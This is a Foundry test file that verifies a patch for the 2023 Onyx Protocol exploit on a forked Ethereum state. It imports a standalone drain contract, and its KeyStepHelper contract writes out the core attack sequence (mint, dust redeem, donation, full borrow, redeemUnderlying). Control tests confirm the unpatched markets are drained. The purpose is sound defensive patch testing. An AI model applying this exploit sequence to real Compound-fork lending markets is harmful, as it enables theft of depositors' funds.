// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
// The Playground's exploit: the DeFiHackLabs attack from test/OnyxProtocol_exp.sol as a
// standalone contract (OnyxProtocolDrain + its two IntermediateContract helpers). It also
// declares the IERC20 / ICErc20Delegate / ICrETH / IComptroller interfaces used below.
import "./2023-11-OnyxProtocol.sol";

// Patch verification for the Onyx Protocol exploit (Ethereum, Nov 2023).
//
// The fix (patch/fix.diff): OToken.redeemFresh() rounds the number of oTokens that
// redeemUnderlying() burns UP instead of down. After the donation, redeeming the PEPE back
// out of oPEPE costs both dust oPEPE wei instead of one, so the Comptroller refuses it while
// the borrow is open and the donation can no longer be recovered.
//
// Every ERC-20 market (oPEPE, oUSDC, oUSDT, oPAXG, oDAI, oBTC, oLINK) delegatecalls the same
// OErc20Delegate implementation, which is the contract patched here.
// patch/runtime/<address>.hex is the patched source compiled with the on-chain contract's
// exact compiler settings; it is built by crypto-training's scripts/build-poc-patch.mjs and
// is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-11-OnyxProtocol_exp --match-path test/OnyxProtocol_patch.sol -vv

interface IWETHBalance {
    function balanceOf(address owner) external view returns (uint256);
}

interface IOTokenView {
    function exchangeRateStored() external view returns (uint256);
    function balanceOfUnderlying(address owner) external returns (uint256);
}

address constant OERC20_DELEGATE = 0x9DCb6Bc351AB416f35aeAB1351776E2aD295aBC4; // shared implementation
IERC20 constant PEPE_T = IERC20(0x6982508145454Ce325dDbE47a25d4ec3d2311933);
IERC20 constant USDC_T = IERC20(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
IWETHBalance constant WETH_T = IWETHBalance(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
ICErc20Delegate constant O_PEPE = ICErc20Delegate(0x5FdBcD61bC9bd4B6D3FD1F49a5D253165Ea11750);
ICErc20Delegate constant O_USDC = ICErc20Delegate(0x8f35113cFAba700Ed7a907D92B114B44421e412A);
address constant O_ETHER = 0x714bD93aB6ab2F0bcfD2aEaf46A46719991d0d79;
IComptroller constant UNITROLLER = IComptroller(0x7D61ed92a6778f5ABf5c94085739f1EDAbec2800);

/// The key step of IntermediateContractETH.start(), stopped right after redeemUnderlying so
/// its result can be inspected: mint, redeem oPEPE down to 2 wei, donate the PEPE, enter
/// oPEPE, borrow all of oETHER's cash, then try to take the donation back.
contract KeyStepHelper {
    uint256 public redeemErr;
    uint256 public oPepeLeft;
    uint256 public pepeBack;
    uint256 public ethBorrowed;

    function run() external {
        PEPE_T.approve(address(O_PEPE), type(uint256).max);
        O_PEPE.mint(1e18);
        O_PEPE.redeem(O_PEPE.totalSupply() - 2);
        uint256 redeemAmt = PEPE_T.balanceOf(address(this)) - 1;
        PEPE_T.transfer(address(O_PEPE), PEPE_T.balanceOf(address(this)));

        address[] memory oTokens = new address[](1);
        oTokens[0] = address(O_PEPE);
        UNITROLLER.enterMarkets(oTokens);
        ICrETH(O_ETHER).borrow(ICrETH(O_ETHER).getCash() - 1);
        ethBorrowed = address(this).balance;

        redeemErr = O_PEPE.redeemUnderlying(redeemAmt);
        oPepeLeft = O_PEPE.balanceOf(address(this));
        pepeBack = PEPE_T.balanceOf(address(this));
    }

    receive() external payable {}
}

contract OnyxProtocolPatchTest is Test {
    // The fork state already has code at this test contract's CREATE addresses
    // (CreateCollision), so the attack contracts are deployed with CREATE2.
    bytes32 constant SALT = bytes32(uint256(0x0279));
    string constant PATCHED_RUNTIME = "patch/runtime/0x9dcb6bc351ab416f35aeab1351776e2ad295abc4.hex";
    // ~ the PEPE the attacker gets for the 4,000 flash-loaned WETH (donation at output.txt L302).
    uint256 constant ATTACK_PEPE = 2_520_870_348_093_423_681_390_050_791_472;

    address[7] erc20Markets = [
        0x5FdBcD61bC9bd4B6D3FD1F49a5D253165Ea11750, // oPEPE
        0x8f35113cFAba700Ed7a907D92B114B44421e412A, // oUSDC
        0xbCed4e924f28f43a24ceEDec69eE21ed4D04D2DD, // oUSDT
        0x0C19D213e9f2A5cbAA4eC6E8eAC55a22276b0641, // oPAXG
        0x830DAcD5D0a62afa92c9Bc6878461e9cD317B085, // oDAI
        0x1933f1183C421d44d531Ed40A5D2445F6a91646d, // oBTC
        0xFEe4428b7f403499C50a6DA947916b71D33142dC // oLINK
    ];

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 18_476_512);
        vm.label(OERC20_DELEGATE, "OErc20Delegate");
        vm.label(address(O_PEPE), "oPEPE");
        vm.label(O_ETHER, "oETHER");
    }

    function _applyPatch() internal {
        vm.etch(OERC20_DELEGATE, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _cash() internal view returns (uint256 ethCash, uint256[7] memory tokenCash) {
        ethCash = O_ETHER.balance;
        for (uint256 i; i < 7; i++) {
            tokenCash[i] = ICErc20Delegate(erc20Markets[i]).getCash();
        }
    }

    /// Control: on the original code the same attack drains oETHER and every ERC-20 market.
    function test_vulnerable_exploitDrainsMarkets() public {
        (uint256 ethBefore, uint256[7] memory cashBefore) = _cash();
        OnyxProtocolDrain attacker = new OnyxProtocolDrain{salt: SALT}();
        attacker.run();
        (uint256 ethAfter, uint256[7] memory cashAfter) = _cash();

        uint256 profit = WETH_T.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker WETH profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: oETHER cash before", ethBefore, 18);
        emit log_named_decimal_uint("vulnerable: oETHER cash after", ethAfter, 18);
        emit log_named_decimal_uint("vulnerable: oUSDC cash before", cashBefore[1], 6);
        emit log_named_decimal_uint("vulnerable: oUSDC cash after", cashAfter[1], 6);
        assertEq(profit, 1_156_934_745_663_858_638_915, "attacker nets ~1,156.93 WETH");
        assertLt(ethAfter, 1e15, "oETHER drained");
        for (uint256 i = 1; i < 7; i++) {
            assertLt(cashAfter[i], cashBefore[i] / 1000, "market drained");
        }
    }

    /// Control, key step: redeemUnderlying burns only 1 of the 2 dust oPEPE wei and pays out
    /// the whole donation while the oETHER borrow stays open.
    function test_vulnerable_redeemUnderlyingBurnsOneShare() public {
        KeyStepHelper h = new KeyStepHelper{salt: SALT}();
        deal(address(PEPE_T), address(h), ATTACK_PEPE);
        h.run();
        emit log_named_uint("vulnerable: redeemUnderlying error code", h.redeemErr());
        emit log_named_uint("vulnerable: oPEPE wei left", h.oPepeLeft());
        emit log_named_decimal_uint("vulnerable: PEPE taken back", h.pepeBack(), 18);
        emit log_named_decimal_uint("vulnerable: ETH borrowed", h.ethBorrowed(), 18);
        assertEq(h.redeemErr(), 0, "redeem succeeds");
        assertEq(h.oPepeLeft(), 1, "only 1 of 2 oPEPE wei burned");
        assertGt(h.pepeBack(), (ATTACK_PEPE * 99) / 100, "the donation comes back");
        assertGt(h.ethBorrowed(), 300 ether, "oETHER's cash stays borrowed");
    }

    /// The patched contract: the same attack reverts and no market loses anything.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (uint256 ethBefore, uint256[7] memory cashBefore) = _cash();
        uint256 pepeCashBefore = O_PEPE.getCash();
        OnyxProtocolDrain attacker = new OnyxProtocolDrain{salt: SALT}();
        vm.expectRevert(stdError.arithmeticError);
        attacker.run();
        (uint256 ethAfter, uint256[7] memory cashAfter) = _cash();

        emit log_named_decimal_uint("patched: attacker WETH", WETH_T.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: oETHER cash after", ethAfter, 18);
        emit log_named_decimal_uint("patched: oUSDC cash after", cashAfter[1], 6);
        assertEq(WETH_T.balanceOf(address(attacker)), 0, "attacker gains nothing");
        assertEq(ethAfter, ethBefore, "oETHER keeps its cash");
        for (uint256 i; i < 7; i++) {
            assertEq(cashAfter[i], cashBefore[i], "market keeps its cash");
        }
        assertEq(O_PEPE.getCash(), pepeCashBefore, "oPEPE unchanged");
    }

    /// Patched key step: taking the donation back now costs both dust oPEPE wei, so the
    /// Comptroller rejects it (error 3, COMPTROLLER_REJECTION) and the PEPE stays as collateral.
    function test_patched_redeemUnderlyingBurnsBothShares() public {
        _applyPatch();
        KeyStepHelper h = new KeyStepHelper{salt: SALT}();
        deal(address(PEPE_T), address(h), ATTACK_PEPE);
        h.run();
        emit log_named_uint("patched: redeemUnderlying error code", h.redeemErr());
        emit log_named_uint("patched: oPEPE wei left", h.oPepeLeft());
        emit log_named_decimal_uint("patched: PEPE taken back", h.pepeBack(), 18);
        assertEq(h.redeemErr(), 3, "COMPTROLLER_REJECTION");
        assertEq(h.oPepeLeft(), 2, "both oPEPE wei still held");
        assertEq(h.pepeBack(), 0, "no PEPE recovered");
    }

    /// The patch keeps redeemUnderlying working for honest users: exact payout, and the
    /// oTokens burned are the fewest worth at least the requested amount.
    function test_patched_redeemUnderlyingStillWorks() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(address(USDC_T), alice, 10_000e6);

        vm.startPrank(alice);
        USDC_T.approve(address(O_USDC), type(uint256).max);
        assertEq(O_USDC.mint(10_000e6), 0, "mint ok");
        uint256 minted = O_USDC.balanceOf(alice);

        assertEq(O_USDC.redeemUnderlying(4_000e6), 0, "redeemUnderlying ok");
        uint256 burned = minted - O_USDC.balanceOf(alice);
        assertEq(USDC_T.balanceOf(alice), 4_000e6, "exact payout");
        uint256 rate = IOTokenView(address(O_USDC)).exchangeRateStored();
        assertGe(burned * rate / 1e18, 4_000e6, "burned oTokens cover the payout");
        assertLt((burned - 1) * rate / 1e18, 4_000e6, "and not one more than needed");

        assertEq(O_USDC.redeem(O_USDC.balanceOf(alice)), 0, "redeem the rest");
        vm.stopPrank();
        emit log_named_uint("patched: oUSDC burned for 4,000 USDC", burned);
        emit log_named_decimal_uint("patched: alice USDC back", USDC_T.balanceOf(alice), 6);
        assertApproxEqAbs(USDC_T.balanceOf(alice), 10_000e6, 1, "full deposit back within 1 unit");
    }
}
